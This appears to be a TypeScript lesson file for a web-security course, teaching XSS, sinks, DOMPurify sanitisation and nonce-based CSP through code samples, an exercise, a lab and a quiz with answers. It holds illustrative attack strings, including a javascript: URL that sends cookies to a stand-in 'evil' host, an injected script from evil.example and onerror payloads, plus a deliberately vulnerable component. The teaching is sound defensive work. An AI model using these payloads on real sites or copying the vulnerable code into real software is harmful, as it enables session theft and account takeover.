import type { LessonSource } from '../../../types';
import { q } from '../../dsl';

export const xssCsp: LessonSource = {
  id: 'prod-xss-csp',
  title: 'Cross-site scripting, sanitisation and Content Security Policy',
  level: 'Advanced',
  summary:
    'How an attacker gets script running in your page, which APIs are dangerous sinks, what React protects you from and what it does not, how to sanitise rich content, and how a strict Content Security Policy limits the damage of a mistake.',
  objectives: [
    'Distinguish stored, reflected and DOM-based XSS and identify the dangerous sinks in frontend code',
    'Render untrusted content safely, using escaping by default and a sanitiser for rich text',
    'Deploy a nonce-based Content Security Policy and Trusted Types, and read violation reports',
  ],
  sections: [
    {
      heading: 'What XSS is and why it is so serious',
      paragraphs: [
        '**Cross-site scripting (XSS)** happens when an attacker gets **their JavaScript to run inside your page**, with your origin\'s full privileges. Once there, it can read anything the page can read: the DOM, the content the user sees, form fields including passwords being typed, and any token kept in `localStorage`. It can make requests as the user, with their cookies, to any of your own endpoints, change what the page shows, and log keystrokes. The browser cannot tell your code from the injected code, so the same-origin policy, which protects you from other sites, does nothing against it. XSS is why "it is only a comment field" is never a reason to be careless.',
        'There are three kinds. **Stored XSS**: the payload is saved on the server, in a comment, a profile name or a product review, and served to every visitor. **Reflected XSS**: the payload is part of the request, such as a search term in the URL, and the server echoes it back, so an attacker has to trick a victim into opening a crafted link. **DOM-based XSS**: the vulnerability is entirely in your client-side code, which reads attacker-controlled data from the URL, `localStorage` or a message, and writes it into the page in a dangerous way, without the server involved at all. Modern single-page apps are mostly exposed to the third kind.',
        'The root cause is always the same: **untrusted data is interpreted as code**. Data from users, from the URL (`location.search`, `location.hash`), from other pages (`postMessage`), from APIs and even from your own database must be treated as untrusted whenever it reaches a place where the browser might run or parse it as HTML or script.',
      ],
    },
    {
      heading: 'Sinks, and what React does for you',
      paragraphs: [
        'A **sink** is a function or property that turns a string into something executable or into markup. The dangerous ones to know are: `element.innerHTML` and `outerHTML`, `document.write`, `insertAdjacentHTML`, `eval` and `new Function`, `setTimeout` or `setInterval` with a string argument, setting `location` or `href` to a `javascript:` URL, `<script>` elements created from data, and in React, **`dangerouslySetInnerHTML`**. The safe equivalents write **text**, not markup: `textContent`, `createElement`, `setAttribute` with a validated value, or `element.append()`.',
        '**React escapes by default.** When you write `<p>{comment}</p>`, React inserts the string as text, so `<img src=x onerror=alert(1)>` appears literally on screen and does nothing. That removes the largest class of XSS bugs. But it protects **only what you render as children and normal attributes**. It does **not** protect you from `dangerouslySetInnerHTML` (the name is a warning), from **`href` and `src` attributes with `javascript:` URLs** (`<a href={userUrl}>` with `javascript:alert(1)` runs on click, so validate that URLs start with `https:` or `http:`), from server-side template injection, from third-party scripts you load, or from libraries that write HTML for you, such as a Markdown renderer set to allow raw HTML.',
        'The same applies to other frameworks and to Server Components: the framework escapes text and leaves the escape hatches to you. A useful review rule is to **search the codebase for every sink** (`dangerouslySetInnerHTML`, `innerHTML`, `eval`, `document.write`, `href={`) and ask of each: where does this data come from, and is it provably safe?',
      ],
      code: [
        {
          lang: 'tsx',
          file: 'xss.tsx',
          code: `// Safe: React renders this as text, even for a hostile string
function Comment({ text }: { text: string }) {
  return <p>{text}</p>;
}

// Dangerous: untrusted HTML straight into the page
function BadBio({ html }: { html: string }) {
  return <div dangerouslySetInnerHTML={{ __html: html }} />;     // XSS if html is attacker-controlled
}

// Dangerous: a javascript: URL runs when the link is clicked
function BadLink({ url }: { url: string }) {
  return <a href={url}>My site</a>;                              // url = "javascript:fetch('//evil/'+document.cookie)"
}

// Safe: only allow web URLs
function safeUrl(input: string): string {
  try {
    const parsed = new URL(input, window.location.origin);
    return parsed.protocol === 'https:' || parsed.protocol === 'http:' ? parsed.href : '#';
  } catch {
    return '#';
  }
}
function GoodLink({ url }: { url: string }) {
  return <a href={safeUrl(url)} rel="noopener noreferrer">My site</a>;
}

// DOM-based XSS in plain code
const name = new URLSearchParams(location.search).get('name') ?? '';
// greeting.innerHTML = 'Hello ' + name;            // vulnerable
greeting.textContent = 'Hello ' + name;              // safe`,
        },
      ],
    },
    {
      heading: 'Rich content: sanitise, do not escape yourself',
      paragraphs: [
        'Sometimes you must render HTML written by users or by an editor: a blog post, a comment with formatting, an email preview. Escaping would destroy the formatting, and a **home-made regex filter is never safe**, because browsers parse HTML in surprising ways and attackers know every trick. The right tool is a maintained **HTML sanitiser** such as **DOMPurify**, which parses the HTML the way a browser does, removes anything not on an allow-list (scripts, event handler attributes, `javascript:` URLs, dangerous SVG) and returns safe markup. Sanitise **as late as possible, right before inserting**, with a strict allow-list of tags and attributes, and keep the sanitiser up to date, since bypasses are found and fixed over time.',
        'For Markdown, use a renderer configured **not to allow raw HTML**, or sanitise its output. For user-supplied **CSS** or **SVG uploads**, serve them from a separate domain or with a restrictive policy, since SVG can contain script. Prefer designs that avoid the problem: store a structured format (a JSON document model from an editor) and render it with your own components, so no raw HTML ever enters the page.',
        'Sanitising is a defence for **your own output**. It is not a replacement for validation on the server and it does not help if the data later reaches a different sink, such as an attribute or a script block, with different rules. Encode for the **context** you output into.',
      ],
      code: [
        {
          lang: 'tsx',
          file: 'sanitize.tsx',
          code: `import DOMPurify from 'dompurify';

function RichText({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'ul', 'ol', 'li', 'br'],   // a strict allow-list
    ALLOWED_ATTR: ['href'],
    ALLOWED_URI_REGEXP: /^https?:/i,                                              // no javascript: URLs
  });
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;                      // only the sanitised output
}

// Hostile input and what survives
// '<img src=x onerror=alert(1)>Hi <b>there</b>'  ->  'Hi <b>there</b>'
// '<a href="javascript:alert(1)">click</a>'       ->  '<a>click</a>'`,
        },
      ],
    },
    {
      heading: 'Content Security Policy and Trusted Types',
      paragraphs: [
        'Even careful teams ship an XSS bug eventually, so you add a second layer that limits what injected script can do. A **Content Security Policy (CSP)** is an HTTP response header that tells the browser which sources of scripts, styles, images, frames and connections are allowed. If an attacker injects `<script>evil()</script>` and your policy allows only scripts that carry a secret **nonce**, the browser refuses to run it, and reports the violation. A weak policy that allows `unsafe-inline` and `unsafe-eval`, or a wide list of host names, gives little protection, since attackers can find an allowed host that serves scripts they control.',
        'The modern, effective approach is a **strict CSP based on nonces**: the server generates a fresh random value per response, sends `Content-Security-Policy: script-src \'nonce-R4nd0m\' \'strict-dynamic\'; object-src \'none\'; base-uri \'none\'`, and adds `nonce="R4nd0m"` to every legitimate script tag. `strict-dynamic` lets those trusted scripts load others, which works with bundlers and tag managers. Add `frame-ancestors` to control who may embed your pages (which also stops clickjacking), `object-src \'none\'`, `base-uri \'none\'` and `form-action`. Roll it out in **report-only** mode first (`Content-Security-Policy-Report-Only`), collect the violation reports, fix what breaks, and then enforce. Next.js and other frameworks support nonces through the proxy or middleware.',
        '**Trusted Types** closes the DOM-XSS gap at the source. With the CSP directive `require-trusted-types-for \'script\'`, the browser throws an error whenever code passes a plain string to a dangerous sink such as `innerHTML`. Only values produced by a **policy you define**, typically one that calls DOMPurify, are accepted, so every path to a sink goes through reviewed code. It is a strong control for large codebases, since it turns a pattern you have to remember into an error the browser enforces.',
      ],
      code: [
        {
          lang: 'ts',
          file: 'proxy.ts',
          code: `import { NextResponse, type NextRequest } from 'next/server';

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');       // fresh for every response
  const csp = [
    "default-src 'self'",
    "script-src 'self' 'nonce-" + nonce + "' 'strict-dynamic'",              // only scripts with the nonce
    "style-src 'self' 'unsafe-inline'",                                     // often needed for CSS-in-JS: weigh it
    "img-src 'self' data: https:",
    "connect-src 'self' https://api.example.com",
    "object-src 'none'",
    "base-uri 'none'",
    "form-action 'self'",
    "frame-ancestors 'none'",                                               // also prevents clickjacking
    'report-uri /csp-reports',
  ].join('; ');

  const headers = new Headers(request.headers);
  headers.set('x-nonce', nonce);                                           // read it in the layout for script tags
  const response = NextResponse.next({ request: { headers } });
  response.headers.set('Content-Security-Policy-Report-Only', csp);        // start in report-only mode
  return response;
}`,
        },
      ],
      walkthrough: {
        title: 'How a nonce-based CSP stops an injected script',
        steps: [
          'A comment field has a stored XSS bug. An attacker posts `<script src="https://evil.example/steal.js"></script>`, which the page inserts unescaped.',
          'A visitor loads the page. The server sent a response header whose `script-src` allows only scripts that carry the nonce for this response.',
          'The browser parses the injected script tag. It has no nonce attribute, and its host is not allowed, so the browser blocks it.',
          'The legitimate bundle scripts carry the correct nonce and run normally, so the site works.',
          'The browser sends a violation report to your `report-uri`, which alerts you that something tried to run an unauthorised script.',
          'You fix the underlying bug (sanitise or escape the comment). The CSP prevented the damage, and the report told you where to look.',
        ],
      },
      callout: {
        tone: 'warn',
        title: 'CSP is a seatbelt, not a licence',
        body: 'A strict policy limits what injected script can do, and reports attempts, but it does not make unsafe sinks safe. Keep escaping by default, sanitising rich text and validating URLs, and treat a CSP violation as a bug to fix.',
      },
    },
    {
      heading: 'Go deeper',
      paragraphs: [
        'Read the OWASP guides on [XSS](https://owasp.org/www-community/attacks/xss/), the [XSS prevention cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html) and the [DOM-based XSS prevention cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html). Practise on the [PortSwigger XSS labs](https://portswigger.net/web-security/cross-site-scripting). Learn [strict CSP](https://web.dev/articles/strict-csp), the [MDN CSP guide](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP), [Trusted Types](https://web.dev/articles/trusted-types), check a policy with the [CSP Evaluator](https://csp-evaluator.withgoogle.com/), and use [DOMPurify](https://github.com/cure53/DOMPurify) for sanitising.',
      ],
    },
  ],
  takeaways: [
    'XSS runs attacker JavaScript with your origin\'s privileges, so it can read data and act as the user.',
    'Stored, reflected and DOM-based XSS all come from untrusted data being interpreted as code.',
    'Dangerous sinks include innerHTML, document.write, eval, javascript: URLs and `dangerouslySetInnerHTML`.',
    'React escapes text by default but not escape hatches or `javascript:` URLs; validate URLs.',
    'Sanitise rich text with a maintained sanitiser and a strict allow-list, never with your own regex.',
    'Use a strict nonce-based CSP, start in report-only mode, and consider Trusted Types.',
  ],
  recall: [
    {
      prompt: 'What makes XSS different from other attacks on your users?',
      answer: 'The attacker\'s script runs in your origin with full privileges, so the browser cannot distinguish it from your own code and the same-origin policy does not help.',
    },
    {
      prompt: 'Name three dangerous sinks.',
      answer: 'innerHTML, document.write, eval, javascript: URLs in href, and dangerouslySetInnerHTML in React.',
    },
    {
      prompt: 'Why is a home-made regex a bad sanitiser?',
      answer: 'Browsers parse HTML in surprising ways, so regex filters are routinely bypassed. A maintained sanitiser parses like a browser and allows only a strict list.',
    },
    {
      prompt: 'How does a nonce-based CSP stop injected scripts?',
      answer: 'Only script tags carrying the per-response secret nonce are allowed to run, so an injected tag without it is blocked and reported.',
    },
  ],
  exercises: [
    {
      title: 'Find the XSS holes and add layers',
      prompt:
        'The component below has four XSS problems. Find each one, say how it would be exploited, and fix it. Then write a CSP for the app and say how you would roll it out safely.',
      starter: {
        lang: 'tsx',
        file: 'exercise.tsx',
        code: `function Profile({ user }: { user: { name: string; bio: string; site: string } }) {
  const params = new URLSearchParams(location.search);
  useEffect(() => {
    document.getElementById('welcome')!.innerHTML = 'Welcome back, ' + params.get('ref');
  }, []);
  return (
    <>
      <h1 dangerouslySetInnerHTML={{ __html: user.name }} />
      <div dangerouslySetInnerHTML={{ __html: user.bio }} />
      <a href={user.site}>Website</a>
      <div id="welcome" />
    </>
  );
}`,
      },
      hints: [
        'Which data comes from the URL, and which from other users?',
        'Which of the rendered values need HTML at all?',
        'What does an href with the javascript: scheme do?',
      ],
      solution: [
        {
          lang: 'tsx',
          file: 'exercise.tsx',
          code: `import DOMPurify from 'dompurify';

// 1. innerHTML with the ref parameter: DOM XSS from a crafted link. Use textContent, or render in React.
// 2. dangerouslySetInnerHTML for the name: stored XSS. The name is text, so render it as a child.
// 3. dangerouslySetInnerHTML for the bio: stored XSS. If formatting is needed, sanitise with an allow-list.
// 4. href={user.site}: a javascript: URL runs on click. Allow only http and https.

function safeUrl(input: string) {
  try { const u = new URL(input); return u.protocol === 'https:' || u.protocol === 'http:' ? u.href : '#'; }
  catch { return '#'; }
}

function Profile({ user }: { user: { name: string; bio: string; site: string } }) {
  const ref = new URLSearchParams(location.search).get('ref') ?? '';
  const cleanBio = DOMPurify.sanitize(user.bio, { ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'], ALLOWED_ATTR: [] });
  return (
    <>
      <h1>{user.name}</h1>
      <div dangerouslySetInnerHTML={{ __html: cleanBio }} />
      <a href={safeUrl(user.site)} rel="noopener noreferrer">Website</a>
      <p>Welcome back, {ref}</p>
    </>
  );
}

// CSP: default-src 'self'; script-src 'self' 'nonce-<per-response>' 'strict-dynamic'; object-src 'none';
// base-uri 'none'; frame-ancestors 'none'; form-action 'self'; connect-src 'self' https://api.example.com;
// require-trusted-types-for 'script'
// Rollout: send it as Content-Security-Policy-Report-Only, collect reports, fix the legitimate violations
// (inline scripts, third-party tags), then enforce it and keep monitoring reports.`,
        },
      ],
      explanation:
        'Text is rendered as text, the only HTML (the bio) goes through a sanitiser with an allow-list, URLs are validated, and the CSP limits the damage of any mistake that remains, rolled out in report-only mode first.',
    },
  ],
  lab: {
    module: 'frontend',
    goal: 'A small app with deliberate stored and DOM-based XSS holes exploited, fixed by escaping and sanitising, and then protected by a nonce-based CSP in report-only and enforcing modes.',
    minutes: 70,
    steps: [
      'Build a comment page that renders comments with `innerHTML` and a profile page that writes a URL parameter into the page. Exploit both locally with `<img src=x onerror=alert(1)>` and show the alert.',
      'Fix them: render text as children, validate URLs for links, and sanitise one rich-text field with DOMPurify and an allow-list. Confirm that the same payloads are now inert.',
      'Add a CSP in report-only mode through your server, proxy or framework, with a per-response nonce. Load the app, collect the reports, and fix the inline script and third-party violations.',
      'Switch to enforcing, then reintroduce an injected script tag and watch the browser block it and report it. Check the policy in the CSP Evaluator and list one weakness it finds.',
    ],
  },
  quiz: [
    q(
      undefined,
      'Which React code is safe for untrusted comment text?',
      [
        'Rendering it as a child inside a p element',
        'Passing it to dangerouslySetInnerHTML',
        'Assigning it to innerHTML in an effect',
        'Building a script tag from it',
      ],
      0,
      'React inserts children as text and escapes them, so markup in the string is displayed literally instead of being parsed.',
    ),
    q(
      'Spot the bug',
      'Clicking this link runs an attacker\'s script when `url` is user-supplied. What is the cause?',
      [
        'A javascript: URL is allowed in href',
        'The anchor lacks a title',
        'The text is not translated',
        'React cannot render links',
      ],
      0,
      'The href attribute can carry a `javascript:` URL, which executes on click. Allow only http and https schemes after parsing the URL.',
      `<a href={user.site}>Website</a>`,
    ),
    q(
      undefined,
      'What should you use to render rich HTML from users?',
      [
        'A maintained sanitiser with an allow-list',
        'A regular expression that removes script tags',
        'The escape function you wrote yourself',
        'The default innerHTML unchanged',
      ],
      0,
      'Sanitisers such as DOMPurify parse HTML like a browser and keep only allowed tags and attributes. Regex filters are routinely bypassed.',
    ),
    q(
      undefined,
      'What does a nonce-based CSP require of a script to run?',
      [
        'It carries this response\'s secret nonce',
        'It is larger than one kilobyte',
        'It is loaded from any https host',
        'It is placed at the bottom of the page',
      ],
      0,
      'The server adds a fresh random nonce to the header and to legitimate script tags, so an injected tag without it is blocked by the browser.',
    ),
    q(
      'Spot the bug',
      'A page greets the user with text from the URL and an attacker steals sessions with a crafted link. What is the root cause?',
      [
        'URL data is written into the page as HTML',
        'The page is being served over HTTPS only',
        'The greeting text is far too short to be safe',
        'The address contains a query string at all',
      ],
      0,
      'Writing attacker-controlled URL data to `innerHTML` is DOM-based XSS. Use `textContent` or render it through React children.',
      `welcome.innerHTML = 'Hello ' + new URLSearchParams(location.search).get('name');`,
    ),
    q(
      'Which is better',
      'You want to adopt a strict CSP without breaking production. What is the safest rollout?',
      [
        'Start in report-only mode, fix reports first',
        'Enforce it at once on every page of the site',
        'Allow unsafe-inline everywhere to avoid breakage',
        'Apply it only to the home page of the site',
      ],
      0,
      'Report-only mode shows what would be blocked without breaking users. You fix legitimate violations, then enforce the policy and keep monitoring reports.',
    ),
  ],
};
